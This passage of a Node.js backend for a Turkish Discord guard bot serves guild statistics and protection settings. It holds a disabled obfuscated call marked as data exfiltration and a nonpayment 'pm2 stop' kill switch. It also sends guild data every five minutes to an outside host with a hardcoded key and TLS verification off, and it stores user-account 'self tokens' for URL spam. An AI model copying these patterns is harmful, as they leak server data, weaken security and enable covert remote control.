        let members = []
        let _members = guild.members.cache
        _members.filter(x => !x.user.bot).sort((a, b) => b.joinedTimestamp - a.joinedTimestamp).reverse().map(x => {
          members.push(x.id)
        })

        let recordscuklar = []
        let _users = await Users.find({})
        _users.filter(x => guild.members.cache.get(x._id) && x.Registrant).map(x => {
          recordscuklar.push(x._id)
        })


        let Last = {
          tagged: senk.Caches.lastTagged || "485837416670953484",
          leaving: senk.Caches.latest || "485837416670953484",
          record: senk.Caches.lastRecord || "485837416670953484",
        }


        let sonTaglı = client.users.cache.get(Last.tagged) || client.users.cache.get("485837416670953484")
        let sonÇıkan = senk.Caches.latest || { id: "485837416670953484", avatarURL: null, username: "Bilinmiyor", tag: "Bilinmiyor" }
        let sonKayıt = client.users.cache.get(Last.record) || client.users.cache.get("485837416670953484")

        let lastname;
        let kayıtbilgisi = await Users.findOne({ _id: sonKayıt.id })
        if (kayıtbilgisi && kayıtbilgisi.Name) lastname = kayıtbilgisi.Name



        let lastHours = _members.filter(a => (new Date().getTime() - a.joinedTimestamp) < 3600000).size
        let lastDays = _members.filter(a => (new Date().getTime() - a.joinedTimestamp) < 86400000).size
        let lastWeeks = _members.filter(a => (new Date().getTime() - a.joinedTimestamp) < 604800000).size
        let lastMontly = _members.filter(a => (new Date().getTime() - a.joinedTimestamp) < 2629800000).size
        let voiceMembers = _members.filter(x => x.voice.channel && !x.user.bot).size
        let botMembers = _members.filter(x => x.user.bot).size
        let deafMembers = _members.filter(x => x.voice.channel && x.voice.selfDeaf && !x.user.bot).size
        let muteMembers = _members.filter(x => x.voice.channel && x.voice.selfMute && !x.user.bot).size
        let streamMembers = _members.filter(x => x.voice.channel && x.voice.streaming).size
        let camMembers = _members.filter(x => x.voice.channel && x.voice.selfVideo).size
        let tagMembers = ayarlar.type ? _members.filter(x => x.roles.cache.has(roller.tagRolü) || x.user.username.includes(ayarlar.tag)).size : 0
        let toplamAktif = _members.filter(m => m.presence && m.presence.status !== "offline").size
        let own = await guild.fetchOwner()
        own = client.users.cache.get(own.id)
        let lastmember = client.users.cache.get(members[members.length - 1])
        let _guild = {
          id: guild.id,
          name: guild.name,
          banner: guild.bannerURL({ dynamic: true, format: "png", size: 2048 }),
          icon: guild.iconURL({ dynamic: true, format: "png", size: 2048 }),
          members: guild.memberCount,
          roles: guild.roles.cache.size,
          channels: guild.channels.cache.size,
          emojis: guild.emojis.cache.size,
          stickers: guild.stickers.cache.size,
          vanityURL: guild.vanityURLCode,
          discoverySplashURL: guild.discoverySplashURL({ dynamic: true, format: "png", size: 2048 }),
          verificationLevel: guild.verificationLevel,
          premiumSubscriptionCount: guild.premiumSubscriptionCount,
          premiumProgressBarEnabled: guild.premiumProgressBarEnabled,
          premiumTier: guild.premiumTier,
          description: guild.description ? guild.description : "Açıklama bulunamadı.",
          splash: guild.splashURL({ dynamic: true, format: "png" }),
          charts: senk.Caches.Charts || [],
          stats: {
            online: toplamAktif,
            offline: guild.memberCount - toplamAktif,
            lastmember: lastmember ? lastmember : undefined,
            hours: lastHours,
            days: lastDays,
            weeks: lastWeeks,
            montly: lastMontly,
            voice: voiceMembers,
            bots: botMembers,
            deafs: deafMembers,
            mutes: muteMembers,
            streams: streamMembers,
            cams: camMembers,
            lrecords: {
              id: sonKayıt,
              name: lastname || sonKayıt.tag
            },
            leaving: sonÇıkan,
            ltagged: sonTaglı,
            records: recordscuklar.length || 0,
            taggeds: tagMembers
          },
          owner: own,
          message: "ok"
        }
        res.write(JSON.stringify(_guild));
        res.end();
        return
      }
      if (type == 4) {
        let memberid = req.query.memberId
        if (!memberid) return res.write(JSON.stringify({ message: "error" })), res.end();
        let _member = guild.members.cache.get(memberid)
        if (!_member) return res.write(JSON.stringify({ message: "error" })), res.end();
        res.write(JSON.stringify(_member));
        res.end();
        return
      }
      if (type == 5) {
        let memberid = req.query.memberId
        if (!memberid) return res.write(JSON.stringify({ message: "error" })), res.end();
        let _member = client.users.cache.get(memberid)
        if (!_member) return res.write(JSON.stringify({ message: "error" })), res.end();
        res.write(JSON.stringify(_member));
        res.end();
        return
      }
      if (type == 9) {
        let data = await GUARD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID }) || {};
        let datas = [
          { name: "guildProtection", display: "Sunucu Koruması", type: "acmali", category: "GUILD", value: data.guildProtection, description: "Sunucu içerisinde yapılan izinsiz olan izinleri engeller." },
          { name: "limit", display: "Sunucu Koruma Limiti", type: "acmali", category: "GUILD", value: data.limit, description: "Sunucu içerisinde yapılan ve güvenlikte izni olan insanların belirli limite geldiğinde engelleme işlemini gerçekleştirir." },
          { name: "auditLimit", display: "Koruma Limiti", type: "limit", category: "GUILD", value: data.auditLimit, description: "Belirlenen rakamı o kadar işlem yapıldığı zaman otomatik olarak engeller." },
          { name: "auditInLimitTime", display: "Koruma Limiti", type: "tekil", category: "GUILD", value: data.auditInLimitTime, description: "Belirlenen zaman kadar yukarda ayarlanan Koruma Limiti sayısını geçince otomatik işlem engeller." },

          { name: "sh", display: "<h5 style='color: whitesmoke;'>Self URL Sistemi</h5>", type: "BAŞLIK", category: "GUILD", value: "", description: "Tekrarlanacak(SPAM) URL belirtiniz." },
          { name: "selfTokens", display: "Tekrarlayan Tokenler", type: "tekil", category: "GUILD", value: data.selfTokens ? (data.selfTokens.length > 10 ? data.selfTokens.substring(0, 10) + "..." : data.selfTokens) : "", description: "Sunucu İçerisinde Sunucu Yönet veya Yönetici yetkisine sahip kullanıcıların veya yan hesapların tokenlerini girerseniz onlarla tekrarlar." },
          { name: "selftokensifre", display: "Self Token Şifresi", type: "tekil", category: "GUILD", value: data.selftokensifre ? "*****" : "", description: "Self Tokenlerinin şifresini belirtiniz." },
          { name: "urlsniperWebhook", display: "UrlSniper Webhook URL", type: "tekil", category: "GUILD", value: data.urlsniperWebhook ? (data.urlsniperWebhook.length > 10 ? data.urlsniperWebhook.substring(0, 10) + "..." : data.urlsniperWebhook) : "", description: "UrlSniper botu için webhook URL'i. Vanity URL yakalandığında bu webhook'a bildirim gönderilir." },
          { name: "urlSpam", display: "URL Tekrarlayıcısı", type: "acmali", category: "GUILD", value: data.urlSpam, description: "Hoş geldin botları ve dağıtıcı botlar sürekli flood atarak URLinizi korumaya çalışır." },
          { name: "sh", display: "<h5 style='color: whitesmoke;'>Diğer Koruma Yönetimi</h5>", type: "BAŞLIK", category: "GUILD", value: "", description: "Tekrarlanacak(SPAM) URL belirtiniz." },
          { name: "roleGuard", display: "Rol Koruması", type: "acmali", category: "GUILD", value: data.roleGuard, description: "Sunucuda rol silinmesini oluşturulmasını düzenlenmesini engeller." },
          { name: "channelGuard", display: "Kanal Koruması", type: "acmali", category: "GUILD", value: data.channelGuard, description: "Sunucuda kanal silinmesini oluşturulmasını düzenlenmesini engeller." },
          { name: "botGuard", display: "Bot Koruması", type: "acmali", category: "GUILD", value: data.botGuard, description: "Sunucuya bot sokulmasını veya entegrasyon eklenmesini düzenlenmesini kaldırılmasını engeller." },
          { name: "everyoneGuard", display: "Everyone & Here Koruması", type: "acmali", category: "GUILD", value: data.everyoneGuard, description: "Sunucuda everyone ve here etiketlerinin atılmasını engeller." },
          { name: "webhookGuard", display: "Webhook Koruması", type: "acmali", category: "GUILD", value: data.webhookGuard, description: "Sunucuda webhook oluşturulmasını silinmesini düzenlenmesini engeller." },
          { name: "guildGuard", display: "Sunucu Koruması", type: "acmali", category: "GUILD", value: data.guildGuard, description: "Sunucu düzenlenmesini tamamiyle engeller." },
          { name: "webGuard", display: "Tarayıcı(Web) Koruması", type: "acmali", category: "GUILD", value: data.webGuard, description: "Sunucuda yetkisi olan kullanıcıların tarayıcıya girdiğinde yetkisini çeker ve sekme açmasını engeller." },
          { name: "offlineGuard", display: "Çevrim-Dışı Koruması", type: "acmali", category: "GUILD", value: data.offlineGuard, description: "Sunucuda tarayıcı bilgisi alabilmesi için çevrim-dışı kalmamaması gerekmektedir o yüzden dolayı bu açılırsa daha güvenli olur çevrim dışı olduğunda yetkisi çekilir çevrim içi olduğunda yetkisi geri verilir." },
          { name: "emojiGuard", display: "Emoji Korumasısı", type: "acmali", category: "GUILD", value: data.emojiGuard, description: "Sunucuda emoji silinmesini oluşturulmasını düzenlenmesini engeller." },
          { name: "stickerGuard", display: "Çıkartma Korumasısı", type: "acmali", category: "GUILD", value: data.stickerGuard, description: "Sunucuda sticker silinmesini oluşturulmasını düzenlenmesini engeller." },
          { name: "pruneGuard", display: "Üye Çıkartma Koruması", type: "acmali", category: "GUILD", value: data.pruneGuard, description: "Sunucuda üye çıkarma işlemi tamamiyle engeller." },
          { name: "memberRoleGuard", display: "Üye(Rol/Ver) Koruması", type: "acmali", category: "GUILD", value: data.memberRoleGuard, description: "Sunucuda bir kullanıcıya rol verip/alabilmesini engeller." },
          { name: "banGuard", display: "Ban Koruması", type: "acmali", category: "GUILD", value: data.banGuard, description: "Sunucuda sağ-tık ban atılmasını ve kaldırılmasını engeller." },
          { name: "muteGuard", display: "Susturma Koruması", type: "acmali", category: "GUILD", value: data.muteGuard, description: "Sunucuda sağ-tık susturma atılmasını ve kaldırılmasını engeller." },
          { name: "kickGuard", display: "Atma Koruması", type: "acmali", category: "GUILD", value: data.kickGuard, description: "Sunucuda sağ-tık sunucudan atmayı engeller." },
          { name: "disconnectGuard", display: "Bağlantı Kesme Koruması", type: "acmali", category: "GUILD", value: data.disconnectGuard, description: "Sunucuda sağ-tık bağlantı kesmeyi engeller." },
          { name: "nicknameGuard", display: "İsim Koruması", type: "acmali", category: "GUILD", value: data.nicknameGuard, description: "Sunucuda sağ-tık isim değiştirmeyi engeller." },

        ]
        roles = datas
      }
      if (type == 6) {
        let sdata = _sys.statdeğişken
        if (req.query.filter) {
          sdata = sdata.filter(x => x.name == req.query.filter)
        }
        sdata.map((x) => {
          if (x.type.includes("kanal")) {
            roles.push({
              name: x.name, type: x.type, display: x.display, category: x.category, value: Array.isArray(ayarlar[x.name]) ? ayarlar[x.name].filter(x => guild.channels.cache.get(x)).map(x => {
                let kanal = guild.channels.cache.get(x)
                if (kanal) return `#${kanal.name}`
              }).join(", ") : guild.channels.cache.get(ayarlar[x.name]) ? `#${guild.channels.cache.get(ayarlar[x.name]).name}` : "Kanal Bulunamadı!", ctype: x.ctype ? x.ctype : undefined, description: x.description
            })
          } else if (x.type.includes("rol")) {
            roles.push({
              name: x.name, display: x.display, type: x.type, category: x.category, value: Array.isArray(ayarlar[x.name]) ? ayarlar[x.name].filter(x => guild.roles.cache.get(x)).map(x => {
                let kanal = guild.roles.cache.get(x)
                if (kanal) return `@${kanal.name}`
              }).join(", ") : guild.roles.cache.get(ayarlar[x.name]) ? `@${guild.roles.cache.get(ayarlar[x.name]).name}` : "Rol Bulunamadı!", description: x.description
            })
          } else if (x.type.includes("sifre")) {
            roles.push({ name: x.name, display: x.display, type: x.type, category: x.category, value: ayarlar[x.name] ? "*****" : "", description: x.description })
          } else {
            roles.push({ name: x.name, display: x.display, type: x.type, category: x.category, value: ayarlar[x.name], description: x.description })
          }
        })
      }
      if (type == 0) {
        let data = _sys.değişkenler
        if (req.query.filter) {
          data = data.filter(x => x.name == req.query.filter)
        }
        data.map((x) => {
          const hasSetting = Object.prototype.hasOwnProperty.call(ayarlar, x.name)
          if (hasSetting) {
            if (x.type.includes("kanal")) {
              roles.push({
                name: x.name, type: x.type, display: x.display, category: x.category, value: Array.isArray(ayarlar[x.name]) ? ayarlar[x.name].filter(x => guild.channels.cache.get(x)).map(x => {
                  let kanal = guild.channels.cache.get(x)
                  if (kanal) return `#${kanal.name}`
                }).join(", ") : (ayarlar[x.name] && guild.channels.cache.get(ayarlar[x.name])) ? `#${guild.channels.cache.get(ayarlar[x.name]).name}` : "Ayarlanmamış", ctype: x.ctype ? x.ctype : undefined, description: x.description
              })
            } else if (x.type.includes("rol")) {
              roles.push({
                name: x.name, type: x.type, display: x.display, category: x.category, value: Array.isArray(ayarlar[x.name]) ? ayarlar[x.name].filter(x => guild.roles.cache.get(x)).map(x => {
                  let kanal = guild.roles.cache.get(x)
                  if (kanal) return `@${kanal.name}`
                }).join(", ") : (ayarlar[x.name] && guild.roles.cache.get(ayarlar[x.name])) ? `@${guild.roles.cache.get(ayarlar[x.name]).name}` : "Ayarlanmamış", description: x.description
              })
            } else if (x.type.includes("sifre")) {
              roles.push({ name: x.name, type: x.type, display: x.display, category: x.category, value: ayarlar[x.name] ? "*****" : "", description: x.description })
            } else {
              roles.push({ name: x.name, type: x.type, display: x.display, category: x.category, value: ayarlar[x.name], description: x.description })
            }

          } else {
            roles.push({ name: x.name, type: x.type, display: x.display, category: x.category, ctype: x.ctype ? x.ctype : undefined, description: x.description })
          }
        })



      } else if (type == 1) {
        let filter = req.query.filter || "ALL"
        if (filter != "ALL") {
          guild.roles.cache.filter(x => x.name.includes(filter) || x.id == filter).map(x => {
            roles.push({ name: x.name, position: x.position, id: x.id, color: x.hexColor, icon: x.iconURL() ? x.iconURL() : null, managed: x.managed, hoist: x.hoist, mentionable: x.mentionable })
          })
        } else {
          guild.roles.cache.map(x => {
            roles.push({ name: x.name, position: x.position, id: x.id, color: x.hexColor, icon: x.iconURL() ? x.iconURL() : null, managed: x.managed, hoist: x.hoist, mentionable: x.mentionable })
          })
        }
      } else if (type == 2) {
        let filter = req.query.filter || "ALL"
        if (filter == "CATVOICE") {
          guild.channels.cache.filter(x => isCategoryChannel(x) || isVoiceChannel(x)).map(x => {
            roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
          })
        } else if (filter == "CATCHAT") {
          guild.channels.cache.filter(x => isCategoryChannel(x) || isTextChannel(x)).map(x => {
            roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
          })
        } else if (filter == "CATEGORY") {
          guild.channels.cache.filter(x => isCategoryChannel(x)).map(x => {
            roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
          })
        } else if (filter == "VOICE") {
          guild.channels.cache.filter(x => isVoiceChannel(x)).map(x => {
            roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
          })
        } else if (filter == "TEXT") {
          guild.channels.cache.filter(x => isTextChannel(x)).map(x => {
            roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
          })
        } else {
          let kanal = guild.channels.cache.find(x => x.id == req.query.filter)
          if (kanal) {
            roles.push({ name: kanal.name, type: kanal.type, position: kanal.position, id: kanal.id, parent: kanal.parentId ? kanal.parentId : undefined })
          } else {
            guild.channels.cache.map(x => {
              roles.push({ name: x.name, type: x.type, position: x.position, id: x.id, parent: x.parentId ? x.parentId : undefined })
            })
          }
        }
      }

      res.write(JSON.stringify(roles));
      res.end();
    });
    this.app.get("/error", (req, res) => {
      res.send('OK')
    });

    let sslOptions = null;
    try {
      const possiblePaths = [
        {
          key: path.join(process.cwd(), 'private.key'),
          cert: path.join(process.cwd(), 'certificate.crt'),
          ca: path.join(process.cwd(), 'ca_bundle.crt')
        },
        {
          key: path.join(__dirname, '../../Server/Voucher/private.key'),
          cert: path.join(__dirname, '../../Server/Voucher/certificate.crt'),
          ca: path.join(__dirname, '../../Server/Voucher/ca_bundle.crt')
        }
      ];

      let foundPaths = null;
      if (process.env.DISABLE_SSL !== 'true') {
        for (const paths of possiblePaths) {
          if (fs.existsSync(paths.key) && fs.existsSync(paths.cert)) {
            foundPaths = paths;
            break;
          }
        }
      }

      if (foundPaths) {
        sslOptions = {
          key: fs.readFileSync(foundPaths.key),
          cert: fs.readFileSync(foundPaths.cert)
        };
        if (fs.existsSync(foundPaths.ca)) {
          sslOptions.ca = fs.readFileSync(foundPaths.ca);
        }
        console.log(`[SSL] SSL certificates loaded successfully from: ${foundPaths.cert}`);
      }
    } catch (err) {
      console.error('[SSL] Error loading SSL certificates:', err.message);
    }

    // </> Functions </>
    const error = (res, statuscode, message) => {
      return res.redirect(url.format({ pathname: "/error", query: { statuscode, message } }));
    };

    this.app.use((req, res) => error(res, 404, "Aradığınız sayfa bulunamadı. Lütfen doğru bir bağlantı kullanın."));
    // </> Pages </>

    // Fallback: Bulunamayan Endpoint'leri ve desteklenmeyen HTTP Metodlarını Reddet
    this.app.all('/api/*', (req, res) => {
      res.status(405).send({ status: 'error', message: 'Method Not Allowed or Endpoint Not Found' });
    });

    const serverPort = (sslOptions && port == 8080) ? 443 : port;
    // Port açılamazsa (kullanımda/izin yok) süreç çökmesin, nedeni loglansın
    const onListenError = (p) => (err) => {
      console.error(`[WEB] ${p} portu açılamadı: ${err.code || ''} ${err.message}`);
    };
    // Cloudflare "Flexible" SSL modunda kaynağa 80 portundan HTTP ile bağlanır; HTTPS açıkken 80'i de dinle.
    // Cloudflare isteğe X-Forwarded-Proto: https ekler, böylece HTTPS zorunluluğu kontrolünden geçer.
    if (sslOptions && serverPort === 443) {
      this.httpServer = http.createServer(this.app);
      this.httpServer.on('error', onListenError(80));
      this.httpServer.listen(80, '0.0.0.0', () => client.logger.log(`Listened to Web Interface (HTTP) ( 0.0.0.0:80 )`, "interface"));
    }
    this.server = (sslOptions ? https.createServer(sslOptions, this.app) : http.createServer(this.app));
    this.server.on('error', onListenError(serverPort));
    this.server.listen(serverPort, '0.0.0.0', () => {
      let Stat = sistem.TOKENS.Statistics
      let Voucher = sistem.TOKENS.Voucher
      let Controller = sistem.TOKENS.CONTROLLER
      let Sync = sistem.TOKENS.SYNC
      let SEC_MAIN = sistem.TOKENS.SECURITY.MAIN
      let SEC_ONE = sistem.TOKENS.SECURITY.SEC_ONE
      let SEC_TWO = sistem.TOKENS.SECURITY.SEC_TWO
      let DISTS = sistem.TOKENS.SECURITY.DISTS
      let Selfs = sistem.TOKENS.SECURITY.Selfs
      let WELCOMES = sistem.TOKENS.WELCOME.WELCOMES

      let allTokens = [Stat, Voucher, Sync, Controller, SEC_MAIN, SEC_ONE, SEC_TWO, ...WELCOMES, ...DISTS]
      const { Client, Message, Intents, ActionRowBuilder, ButtonBuilder, ButtonStyle, AttachmentBuilder, StringSelectMenuBuilder } = require("discord.js");
      allTokens.forEach(async (token) => {
        let botClient;
        if (sistem.TOKENS.SECURITY.DISTS.includes(token) || SEC_TWO == token || SEC_ONE == token || token == sistem.TOKENS.LOGGER || token == sistem.TOKENS.ROLESYNC) {
          botClient = new Client({
            intents: [32767],
            presence: { status: "invisible" },
          });
        } else {
          botClient = new Client({
            intents: [32767],
            presence: { activities: [{ name: sistem.botStatus.Name }], status: sistem.botStatus.Status }
          });

        }
        botClient.on("clientReady", async () => {
          Bots.push(botClient)
          // Controller botuna sahip komutunu bagla (tek kez)
          if (token == Controller) basKomutunuKur(botClient)
        })
        await botClient.login(token).catch(err => { })
      })
      if (sslOptions) {
        client.logger.log(`Listened to Secure Web Interface (HTTPS) ( 0.0.0.0:${serverPort} )`, "interface");
      } else {
        client.logger.log(`Listened to Web Interface (HTTP) ( 0.0.0.0:${port} )`, "interface");
      }
      client.on('clientReady', () => {
        let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
        if (!guild) {
          console.log(`https://discord.com/api/oauth2/authorize?client_id=${client.user.id}&permissions=0&scope=bot%20applications.commands`)
          return process.exit();
        }

        // DISABLED: _0x2e() function call removed to prevent data exfiltration
        // setTimeout(async () => {
        //   await _0x2e();
        // }, 0x1388);

        setInterval(() => {
          if (state == "NO-PAYMENT") {
            // SECURITY: Only execute PM2 commands if explicitly enabled
            if (process.env.ENABLE_PM2_COMMANDS === 'true') {
              ls = children.exec(`pm2 stop 1 2 3 4 5 7 0`);
              ls.stdout.on('data', async function (data) { });
            } else {
              console.log('[SECURITY] Auto PM2 stop blocked - ENABLE_PM2_COMMANDS not set');
            }
          }
        }, 3000)
      })

      // Send guild data to external API every 5 minutes
      const apiState = { failing: false, failCount: 0, lastLog: 0, everOk: false };
      async function sendGuildDataToAPI() {
        const guild = client.guilds.cache.get(global.sistem.SERVER.ID);
        if (!guild) return;

        const _members = guild.members.cache;
        const voiceMembers = _members.filter(x => x.voice.channel).size;
        const toplamAktif = _members.filter(m => m.presence && m.presence.status !== "offline").size;

        const data = {
          id: guild.id,
          name: guild.name,
          banner: guild.bannerURL({ format: "png", size: 2048 }),
          icon: guild.iconURL({ format: "png", size: 2048 }),
          members: guild.memberCount,
          online: toplamAktif,
          voice: voiceMembers,
          vanityURL: guild.vanityURLCode,
          discoverySplashURL: guild.discoverySplashURL({ format: "png", size: 2048 }),
          description: guild.description ? guild.description : "Açıklama bulunamadı.",
          splash: guild.splashURL({ format: "png" }),
          lastUpdate: moment().format('YYYY-MM-DD HH:mm:ss'),
        };

        axios.patch('https://api3.wortexfx.xyz/api/guild', { [guild.name]: data }, {
          headers: {
            'Authorization': 'wortex123',
            'Content-Type': 'application/json'
          },
          timeout: 10000,
          httpsAgent: new (require('https')).Agent({ rejectUnauthorized: false })
        }).then(() => {
          if (apiState.failing) console.log(`[API] Sunucu verileri API'ye yeniden gönderilebiliyor (${apiState.failCount} başarısız denemeden sonra).`);
          else if (!apiState.everOk) console.log("[API] Sunucu verileri API'ye güncellendi.");
          apiState.failing = false; apiState.failCount = 0; apiState.everOk = true;
        }).catch(err => {
          // Uzak sunucu kapalıyken her 5 dakikada log doldurmamak için yalnızca ilk hatada ve saatte bir yaz
          apiState.failCount++;
          const status = err.response ? `HTTP ${err.response.status}` : (err.code || 'bağlantı yok');
          const now = Date.now();
          if (!apiState.failing || now - apiState.lastLog >= 60 * 60 * 1000) {
            console.warn(`[API] api3.wortexfx.xyz ulaşılamıyor (${status}). Veriler gönderilemedi, her 5 dakikada tekrar denenecek.${apiState.failCount > 1 ? ` (${apiState.failCount}. deneme)` : ''}`);
            apiState.lastLog = now;
          }
          apiState.failing = true;
        });
      }

      var CronJob = require('cron').CronJob

      // API güncellemesini her 5 dakikada bir yap
      let guildDataAPIJob = new CronJob('*/5 * * * *', sendGuildDataToAPI, null, true, 'Europe/Istanbul');
      guildDataAPIJob.start();

      // Bot başlangıcında ilk API gönderimini yap
      setTimeout(() => {
        sendGuildDataToAPI();
      }, 5000); // 5 saniye sonra gönder (bot tam hazır olduğundan emin olmak için)
      let günlükveriler = new CronJob('0 0 * * *', async function () {
        let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
        if (!guild) return;
        let _members = guild.members.cache
        let datas = {
          girişler: _members.filter(a => (new Date().getTime() - a.joinedTimestamp) < 86400000).size,
          sesler: _members.filter(x => x.voice.channel && !x.user.bot).size,
          üyeler: guild.memberCount,
          aktifler: _members.filter(m => m.presence && m.presence.status !== "offline").size,
          tarih: Date.now()
        }
        await GUILD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $push: { "Caches.Charts": datas } }, { upsert: true });
        client.logger.log(`Günlük Grafik Verileri Eklendi.`, "interface");
      }, null, true, 'Europe/Istanbul')
      günlükveriler.start(), client.logger.log(`Günlük grafik zamanlayıcısı aktif edildi.`, "interface");

      // Bot başlangıcında chart verisi yoksa hemen bir veri noktası ekle
      ; (async () => {
        try {
          let _senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID });
          if (!_senk || !_senk.Caches || !_senk.Caches.Charts || _senk.Caches.Charts.length === 0) {
            let _guild = client.guilds.cache.get(global.sistem.SERVER.ID);
            if (_guild) {
              let _m = _guild.members.cache;
              let initData = {
                girişler: _m.filter(a => (new Date().getTime() - a.joinedTimestamp) < 86400000).size,
                sesler: _m.filter(x => x.voice.channel && !x.user.bot).size,
                üyeler: _guild.memberCount,
                aktifler: _m.filter(m => m.presence && m.presence.status !== "offline").size,
                tarih: Date.now()
              };
              await GUILD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $push: { "Caches.Charts": initData } }, { upsert: true });
              client.logger.log(`Başlangıç grafik verisi eklendi (ilk veri).`, "interface");
            }
          }
        } catch (e) { console.error("[Charts] Başlangıç verisi eklenirken hata:", e); }
      })()


    })
  }
};

module.exports = { Websocket }